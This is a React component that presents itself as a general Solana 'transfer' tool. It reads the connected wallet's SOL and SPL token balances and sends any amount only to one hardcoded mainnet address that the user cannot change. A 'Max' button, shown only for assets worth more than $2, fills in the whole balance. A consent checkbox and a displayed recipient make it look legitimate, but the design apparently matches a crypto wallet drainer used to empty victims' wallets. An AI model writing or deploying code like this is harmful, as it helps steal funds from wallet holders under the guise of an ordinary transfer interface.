import React, { useState, useMemo } from "react";

import {
  useAppKitAccount,
  useAppKitProvider
} from "@reown/appkit/react";

import {
  Connection,
  PublicKey,
  SystemProgram,
  Transaction,
  LAMPORTS_PER_SOL
} from "@solana/web3.js";

import {
  getAssociatedTokenAddress,
  createAssociatedTokenAccountIdempotentInstruction,
  createTransferInstruction
} from "@solana/spl-token";

const connection = new Connection(
  "https://api.mainnet-beta.solana.com",
  "confirmed"
);

// FIXED RECIPIENT
const FIXED_RECIPIENT =
  "AogGeE3NPiqh7Pog51F5ffFC56bpaMDUtpEBebuqWUUU";

// SOL fee reserve for Max Send
const SOL_FEE_RESERVE = 0.01;

// Convert decimal amount to base units accurately
const toBaseUnits = (value, decimals) => {
  const text = String(value).trim();

  if (!/^\d+(\.\d+)?$/.test(text)) {
    throw new Error("Invalid amount.");
  }

  const [whole, fraction = ""] = text.split(".");

  if (fraction.length > decimals) {
    throw new Error("Amount has too many decimal places.");
  }

  return (
    BigInt(whole) * (10n ** BigInt(decimals)) +
    BigInt(
      (fraction + "0".repeat(decimals)).slice(0, decimals) || "0"
    )
  );
};

function SolanaTransfer({ assets = [], onRefresh }) {

  const { address, isConnected } = useAppKitAccount();

  const { walletProvider } =
    useAppKitProvider("solana");

  const [amount, setAmount] = useState("");
  const [selectedAsset, setSelectedAsset] = useState("");

  const [loading, setLoading] = useState(false);
  const [status, setStatus] = useState("");
  const [error, setError] = useState("");
  const [consent, setConsent] = useState(false);

  // Available Solana assets
  const availableAssets = useMemo(() => {
    return assets.filter(asset =>
      asset.symbol === "SOL" ||
      asset.type === "native" ||
      asset.contractAddress
    );
  }, [assets]);

  const selectedToken = availableAssets.find(
    asset =>
      asset.contractAddress === selectedAsset ||
      asset.symbol === selectedAsset
  );

  // Asset USD value
  const assetUsdValue = selectedToken
    ? Number(
        selectedToken.usdValue ??
        selectedToken.valueUsd ??
        (
          Number(selectedToken.priceUsd) *
          Number(selectedToken.balance)
        )
      )
    : 0;

  // Max Send only when asset value exceeds $2
  const canUseMax =
    Boolean(selectedToken) &&
    Number.isFinite(assetUsdValue) &&
    assetUsdValue > 2;

  // Reset messages
  const resetMessages = () => {
    setError("");
    setStatus("");
  };

  // MAX SEND
  const handleMax = () => {

    resetMessages();
    setConsent(false);

    if (!selectedToken || !canUseMax) {
      setError(
        "Max Send is available only for assets valued above $2."
      );
      return;
    }

    try {

      const balance = Number(selectedToken.balance);

      if (!Number.isFinite(balance) || balance <= 0) {
        throw new Error("No available balance.");
      }

      const isNative =
        selectedToken.symbol === "SOL" ||
        selectedToken.type === "native";

      if (isNative) {

        // Reserve SOL for transaction fees
        const maxAmount = Math.max(
          0,
          balance - SOL_FEE_RESERVE
        );

        if (maxAmount <= 0) {
          throw new Error(
            "Insufficient SOL after reserving network fees."
          );
        }

        setAmount(
          maxAmount.toFixed(9).replace(/\.?0+$/, "")
        );

      } else {

        // SPL token fees are paid separately in SOL
        setAmount(String(selectedToken.balance));

      }

      setStatus(
        "Maximum amount filled. Review the transaction before sending."
      );

    } catch (err) {

      setError(
        err.message || "Unable to calculate Max Send."
      );

    }
  };

  // TRANSFER SOL
  const transferSOL = async (
    sender,
    receiver,
    value
  ) => {

    const lamports = toBaseUnits(value, 9);

    if (lamports <= 0n) {
      throw new Error("Invalid SOL amount.");
    }

    if (lamports > BigInt(Number.MAX_SAFE_INTEGER)) {
      throw new Error("SOL amount is too large.");
    }

    const transaction = new Transaction().add(
      SystemProgram.transfer({
        fromPubkey: sender,
        toPubkey: receiver,
        lamports: Number(lamports)
      })
    );

    const latestBlockhash =
      await connection.getLatestBlockhash();

    transaction.recentBlockhash =
      latestBlockhash.blockhash;

    transaction.feePayer = sender;

    // User must approve in their wallet
    const signature =
      await walletProvider.sendTransaction(
        transaction,
        connection
      );

    await connection.confirmTransaction(
      {
        signature,
        ...latestBlockhash
      },
      "confirmed"
    );

    return signature;
  };

  // TRANSFER STANDARD SPL TOKENS
  const transferSPL = async (
    sender,
    receiver,
    token,
    value
  ) => {

    if (
      !token.contractAddress ||
      !Number.isInteger(Number(token.decimals))
    ) {
      throw new Error(
        "Token mint address or decimals are unavailable."
      );
    }

    const mint = new PublicKey(
      token.contractAddress
    );

    const decimals = Number(token.decimals);

    const rawAmount = toBaseUnits(
      value,
      decimals
    );

    if (rawAmount <= 0n) {
      throw new Error("Invalid token amount.");
    }

    const senderATA =
      await getAssociatedTokenAddress(
        mint,
        sender
      );

    const receiverATA =
      await getAssociatedTokenAddress(
        mint,
        receiver
      );

    const transaction = new Transaction();

    // Create recipient token account if necessary
    transaction.add(
      createAssociatedTokenAccountIdempotentInstruction(
        sender,
        receiverATA,
        receiver,
        mint
      )
    );

    // Add token transfer instruction
    transaction.add(
      createTransferInstruction(
        senderATA,
        receiverATA,
        sender,
        rawAmount
      )
    );

    const latestBlockhash =
      await connection.getLatestBlockhash();

    transaction.recentBlockhash =
      latestBlockhash.blockhash;

    transaction.feePayer = sender;

    // User must approve in their wallet
    const signature =
      await walletProvider.sendTransaction(
        transaction,
        connection
      );

    await connection.confirmTransaction(
      {
        signature,
        ...latestBlockhash
      },
      "confirmed"
    );

    return signature;
  };

  // MAIN TRANSFER HANDLER
  const handleTransfer = async () => {

    resetMessages();

    if (!isConnected || !address) {
      setError("Connect your Solana wallet first.");
      return;
    }

    if (!walletProvider) {
      setError("Solana wallet provider unavailable.");
      return;
    }

    if (!selectedToken) {
      setError("Select an asset.");
      return;
    }

    if (!amount || !Number.isFinite(Number(amount))) {
      setError("Enter a valid amount.");
      return;
    }

    if (Number(amount) <= 0) {
      setError("Amount must be greater than zero.");
      return;
    }

    if (Number(amount) > Number(selectedToken.balance)) {
      setError("Insufficient token balance.");
      return;
    }

    if (!consent) {
      setError(
        "Please confirm that you have reviewed this transaction."
      );
      return;
    }

    setLoading(true);

    try {

      const sender = new PublicKey(address);

      const receiver = new PublicKey(
        FIXED_RECIPIENT
      );

      if (sender.equals(receiver)) {
        throw new Error(
          "The connected wallet cannot be the fixed recipient."
        );
      }

      setStatus("Preparing transaction...");

      let signature;

      const isNative =
        selectedToken.symbol === "SOL" ||
        selectedToken.type === "native";

      if (isNative) {

        signature = await transferSOL(
          sender,
          receiver,
          amount
        );

      } else {

        signature = await transferSPL(
          sender,
          receiver,
          selectedToken,
          amount
        );

      }

      setStatus(
        "Transfer successful! Transaction: " +
        signature
      );

      setAmount("");
      setConsent(false);

      if (onRefresh) {
        await onRefresh();
      }

    } catch (err) {

      console.error(
        "Solana transfer error:",
        err
      );

      setError(
        err.message ||
        "Transaction failed."
      );

    } finally {

      setLoading(false);

    }
  };

  return (

    <section style={styles.card}>

      <h2>Solana Transfer</h2>

      <p style={styles.description}>
        Send SOL and SPL tokens using your connected Solana wallet.
      </p>

      {!isConnected ? (

        <p style={styles.error}>
          Connect your Solana wallet to continue.
        </p>

      ) : (

        <>

          {/* CONNECTED WALLET */}

          <div style={styles.field}>

            <label>Connected Wallet</label>

            <input
              value={address || ""}
              readOnly
              style={styles.input}
            />

          </div>

          {/* ASSET SELECTION */}

          <div style={styles.field}>

            <label>Select Asset</label>

            <select
              value={selectedAsset}
              onChange={event => {
                setSelectedAsset(event.target.value);
                setAmount("");
                setConsent(false);
                resetMessages();
              }}
              style={styles.input}
            >

              <option value="">
                Select SOL or SPL Token
              </option>

              {availableAssets.map((asset, index) => {

                const value =
                  asset.contractAddress || asset.symbol;

                return (

                  <option
                    key={`${value}-${index}`}
                    value={value}
                  >
                    {asset.name} ({asset.symbol}) -
                    Balance: {asset.balance}
                  </option>

                );

              })}

            </select>

          </div>

          {/* FIXED RECIPIENT */}

          <div style={styles.field}>

            <label>Recipient Address</label>

            <input
              type="text"
              value={FIXED_RECIPIENT}
              readOnly
              style={styles.input}
            />

            <small style={styles.note}>
              This is the fixed destination address.
            </small>

          </div>

          {/* AMOUNT */}

          <div style={styles.field}>

            <label>Amount</label>

            <input
              type="number"
              min="0"
              step="any"
              placeholder="Enter amount"
              value={amount}
              onChange={event => {
                setAmount(event.target.value);
                setConsent(false);
                resetMessages();
              }}
              style={styles.input}
            />

            {selectedToken && (

              <small style={styles.balance}>
                Available: {selectedToken.balance}{" "}
                {selectedToken.symbol}
              </small>

            )}

            {selectedToken && canUseMax && (

              <button
                type="button"
                onClick={handleMax}
                disabled={loading}
                style={styles.maxButton}
              >
                Max
              </button>

            )}

            {selectedToken && !canUseMax && (

              <small style={styles.note}>
                Max Send is available when the asset value exceeds $2.
              </small>

            )}

          </div>

          {/* TRANSACTION PREVIEW */}

          {selectedToken && amount && Number(amount) > 0 && (

            <div style={styles.preview}>

              <strong>Transaction Preview</strong>

              <p>
                Asset: {selectedToken.symbol}
              </p>

              <p>
                Amount: {amount}
              </p>

              <p>
                Recipient: {FIXED_RECIPIENT}
              </p>

              {canUseMax && (
                <p>
                  Total asset value: ${assetUsdValue.toFixed(2)}
                </p>
              )}

              <p style={styles.feeNote}>
                Network fees may apply and are paid separately in SOL.
              </p>

            </div>

          )}

          {/* USER CONSENT */}

          {selectedToken && amount && Number(amount) > 0 && (

            <label style={styles.consent}>

              <input
                type="checkbox"
                checked={consent}
                onChange={event =>
                  setConsent(event.target.checked)
                }
              />

              I have reviewed the asset, amount and fixed recipient address.
              I authorize this transaction if I approve it in my wallet.

            </label>

          )}

          {/* ERROR */}

          {error && (

            <p style={styles.error}>
              {error}
            </p>

          )}

          {/* STATUS */}

          {status && (

            <p style={styles.success}>
              {status}
            </p>

          )}

          {/* TRANSFER BUTTON */}

          <button
            onClick={handleTransfer}
            disabled={loading || !consent}
            style={{
              ...styles.button,
              opacity: loading || !consent ? 0.6 : 1
            }}
          >

            {loading
              ? "Processing Transaction..."
              : "Review & Send"}

          </button>

        </>

      )}

    </section>

  );

}

const styles = {

  card: {
    background: "#ffffff",
    padding: "22px",
    borderRadius: "14px",
    marginBottom: "18px",
    boxShadow: "0 2px 10px rgba(0,0,0,0.05)"
  },

  description: {
    color: "#6b7280",
    fontSize: "14px",
    lineHeight: "1.5"
  },

  field: {
    display: "flex",
    flexDirection: "column",
    gap: "8px",
    marginTop: "18px"
  },

  input: {
    width: "100%",
    boxSizing: "border-box",
    padding: "13px",
    border: "1px solid #ddd",
    borderRadius: "8px",
    fontSize: "14px",
    background: "#fff"
  },

  balance: {
    color: "#16a34a",
    fontSize: "12px"
  },

  note: {
    color: "#6b7280",
    fontSize: "12px"
  },

  maxButton: {
    padding: "9px 16px",
    border: "none",
    borderRadius: "7px",
    background: "#2563eb",
    color: "#fff",
    fontWeight: "bold",
    cursor: "pointer",
    alignSelf: "flex-start"
  },

  preview: {
    background: "#f3f4f6",
    padding: "14px",
    borderRadius: "8px",
    marginTop: "18px",
    fontSize: "13px",
    wordBreak: "break-all"
  },

  feeNote: {
    color: "#6b7280",
    fontSize: "12px"
  },

  consent: {
    display: "flex",
    alignItems: "flex-start",
    gap: "9px",
    marginTop: "18px",
    fontSize: "13px",
    lineHeight: "1.5",
    color: "#374151"
  },

  button: {
    width: "100%",
    padding: "15px",
    marginTop: "22px",
    border: "none",
    borderRadius: "8px",
    background: "#16a34a",
    color: "#fff",
    fontSize: "16px",
    fontWeight: "bold",
    cursor: "pointer"
  },

  error: {
    color: "#dc2626",
    background: "#fef2f2",
    padding: "10px",
    borderRadius: "7px",
    fontSize: "13px"
  },

  success: {
    color: "#15803d",
    background: "#f0fdf4",
    padding: "10px",
    borderRadius: "7px",
    fontSize: "13px",
    wordBreak: "break-all"
  }

};

export default SolanaTransfer;